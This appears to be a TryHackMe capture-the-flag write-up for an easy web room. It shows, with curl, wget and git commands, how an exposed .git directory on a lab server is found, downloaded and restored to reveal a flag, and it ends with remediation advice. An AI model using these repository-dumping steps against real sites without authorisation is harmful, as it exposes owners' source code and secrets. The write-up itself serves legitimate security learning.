# 🏨 Room 404 — TryHackMe Write-up

- **Category:** Web Security
- **Difficulty:** Easy
- **Target:** Byte Lotus Guest Experience Platform (`http://<TARGET_IP>:8080`)
- **Key Skills & Tools:** Exposed `.git` Directory, Source Code Review, `curl`, `wget`, `git`

---

## 🎯 Scenario

The Byte Lotus customer experience platform was rushed into production by a developer working the night shift, leaving more than just the web application exposed on port `8080`. The objective is to locate the exposed source code and retrieve the hidden flag.

---

## 🔍 Reconnaissance & Enumeration

1. **Inspecting the Web Application:**
   Querying the main endpoint on port `8080` returns a standard HTML landing page (`Byte Lotus`) running on `Werkzeug/3.0.1 Python/3.12.3` with a `/booking` link, without any direct secrets in the HTML source.

2. **Checking for Exposed Files & Version Control:**
   Testing common sensitive endpoints (`robots.txt`, `.git/HEAD`) reveals that the `.git` directory is publicly accessible:

   ```bash
   curl -i http://<TARGET_IP>:8080/.git/HEAD
   ```

   **Response (`200 OK`):**
   ```text
   ref: refs/heads/main
   ```

---

## 💥 Exploitation

1. **Dumping the Exposed `.git` Repository:**
   Using `wget` recursively to download the entire `.git` directory structure from the web server:

   ```bash
   mkdir byte_lotus && cd byte_lotus
   wget -r --no-parent http://<TARGET_IP>:8080/.git/
   cd <TARGET_IP>:8080/
   ```

2. **Restoring Working Files & Inspecting Commit History:**
   Reconstructing the repository files from the `main` branch and inspecting the project files and commit logs:

   ```bash
   git checkout -- .
   ls -la
   cat README.md app.js
   git log -p
   ```

3. **Retrieving the Flag:**
   The restored `README.md` file (and initial commit `0f13550b4cb13e9f30c61d5b342c532d21e45bda`) contains internal staging notes along with the flag:

   ```text
   Staging flag (remove before launch): THM{******************************}
   ```

---

## 🛡️ Remediation

- **Block `.git` access** at the web server / reverse proxy level (e.g., return `403 Forbidden` or `404 Not Found` for any request matching `/\.git`).
- **Deploy clean build artifacts** rather than cloning raw Git repositories directly into web-accessible production directories.
- **Never commit secrets or staging flags** into version control; use environment variables or secret managers instead.
